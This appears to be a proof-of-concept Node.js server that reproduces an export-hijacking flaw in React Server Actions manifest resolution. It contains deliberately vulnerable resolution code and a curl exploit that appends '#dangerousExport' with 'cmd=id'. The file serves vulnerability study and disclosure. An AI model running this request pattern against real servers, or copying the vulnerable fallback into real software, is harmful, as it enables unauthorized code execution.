/**
 * Reproduction of the React Server Actions manifest export hijacking vulnerability.
 * 
 * Even with manifest validation, the EXPORT NAME is attacker-controlled!
 * This allows calling ANY export from a manifested module, not just the
 * registered server action.
 */

import http from 'node:http';
import { fileURLToPath } from 'node:url';
import { dirname, resolve } from 'node:path';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

/**
 * Simulates a server manifest that maps action IDs to module metadata.
 * In real React, this contains module IDs and chunk information.
 */
const serverManifest = {
    // A "safe" registered action - only the 'safeAction' export is intended
    'safe-actions': {
        id: resolve(__dirname, 'module-with-multiple-exports.mjs'),
        name: 'safeAction',  // The intended export
        chunks: []
    }
};

/**
 * Simulates Webpack/Turbopack/Parcel resolveServerReference.
 * The key vulnerability: export name can be overridden by attacker!
 */
function resolveServerReference(bundlerConfig, id) {
    let name = '';
    let resolvedModuleData = bundlerConfig[id];
    
    if (resolvedModuleData) {
        // Full match - use the manifest's export name
        name = resolvedModuleData.name;
        console.log(`[MANIFEST] Full match for "${id}", using manifest name: "${name}"`);
    } else {
        // Fallback: try to find module by splitting at #
        const idx = id.lastIndexOf('#');
        if (idx !== -1) {
            name = id.slice(idx + 1);  // <-- ATTACKER CONTROLLED!
            resolvedModuleData = bundlerConfig[id.slice(0, idx)];
            console.log(`[MANIFEST] Partial match, module: "${id.slice(0, idx)}", export: "${name}" (from input!)`);
        }
        
        if (!resolvedModuleData) {
            throw new Error(`Could not find module "${id}" in manifest`);
        }
    }
    
    return {
        specifier: resolvedModuleData.id,
        name: name  // This can be attacker-controlled!
    };
}

const asyncModuleCache = new Map();

async function preloadModule(metadata) {
    const existingPromise = asyncModuleCache.get(metadata.specifier);
    if (existingPromise) return existingPromise;
    
    console.log(`[LOAD] Importing: ${metadata.specifier}`);
    const modulePromise = import(metadata.specifier);
    asyncModuleCache.set(metadata.specifier, modulePromise);
    return modulePromise;
}

async function requireModule(metadata) {
    const promise = asyncModuleCache.get(metadata.specifier);
    if (!promise) throw new Error('Module not preloaded');
    const moduleExports = await promise;
    
    // VULNERABILITY: metadata.name can be attacker-controlled!
    console.log(`[REQUIRE] Getting export "${metadata.name}" from module`);
    return moduleExports[metadata.name];
}

async function loadServerReference(bundlerConfig, id) {
    const serverReference = resolveServerReference(bundlerConfig, id);
    await preloadModule(serverReference);
    return requireModule(serverReference);
}

async function decodeAction(body, manifest) {
    const formData = new FormData();
    let action = null;

    for (const [key, value] of body.entries()) {
        if (!key.startsWith('$ACTION_')) {
            formData.append(key, value);
            continue;
        }
        
        if (key.startsWith('$ACTION_ID_')) {
            const id = key.slice(11);
            console.log(`[DECODE] Action ID from request: ${id}`);
            action = loadServerReference(manifest, id, null);
            continue;
        }
    }

    if (action === null) return null;
    const fn = await action;
    return fn.bind(null, formData);
}

async function parseMultipart(req) {
    return new Promise((resolve, reject) => {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', () => {
            const formData = new FormData();
            const boundary = req.headers['content-type'].split('boundary=')[1];
            const parts = body.split(`--${boundary}`);
            
            for (const part of parts) {
                if (part.includes('Content-Disposition')) {
                    const nameMatch = part.match(/name="([^"]+)"/);
                    if (nameMatch) {
                        const name = nameMatch[1];
                        const valueStart = part.indexOf('\r\n\r\n') + 4;
                        const valueEnd = part.lastIndexOf('\r\n');
                        const value = part.slice(valueStart, valueEnd);
                        formData.append(name, value);
                    }
                }
            }
            resolve(formData);
        });
        req.on('error', reject);
    });
}

const server = http.createServer(async (req, res) => {
    console.log(`\n${'='.repeat(60)}\n${req.method} ${req.url}`);
    
    if (req.method === 'POST') {
        try {
            const formData = await parseMultipart(req);
            
            console.log('[INFO] FormData fields:');
            for (const [key, value] of formData.entries()) {
                console.log(`  ${key} = ${value}`);
            }
            
            const action = await decodeAction(formData, serverManifest);
            
            if (action) {
                console.log('[INVOKE] Calling action...');
                const result = await action();
                console.log('[RESULT]', result);
                
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ success: true, result }));
            } else {
                res.writeHead(400);
                res.end(JSON.stringify({ error: 'No action found' }));
            }
        } catch (error) {
            console.error('[ERROR]', error.message);
            res.writeHead(500);
            res.end(JSON.stringify({ error: error.message }));
        }
    } else {
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head><title>Manifest Export Hijacking PoC</title></head>
<body>
    <h1>React Server Actions - Manifest Export Hijacking</h1>
    
    <h2>The Problem</h2>
    <p>Even with manifest validation, the <strong>export name</strong> is attacker-controlled!</p>
    
    <h2>Registered Action</h2>
    <pre>manifest["safe-actions"] = { 
    id: "module-with-multiple-exports.mjs",
    name: "safeAction"  // Only this export is intended
}</pre>
    
    <h2>Legitimate Request</h2>
    <pre>$ACTION_ID_safe-actions  →  calls safeAction()</pre>
    
    <h2>Attack: Hijack to Different Export</h2>
    <pre>$ACTION_ID_safe-actions#dangerousExport  →  calls dangerousExport()!</pre>
    
    <h2>Exploit</h2>
    <pre>curl -X POST http://localhost:3335/ \\
  -F '$ACTION_ID_safe-actions#dangerousExport=' \\
  -F 'cmd=id'</pre>
</body>
</html>
        `);
    }
});

const PORT = process.env.PORT || 3335;
server.listen(PORT, () => {
    console.log(`[*] Manifest hijacking demo on http://localhost:${PORT}`);
    console.log('[*] Registered action: "safe-actions" → safeAction()');
    console.log('[*] Attack: "safe-actions#dangerousExport" → dangerousExport()');
});
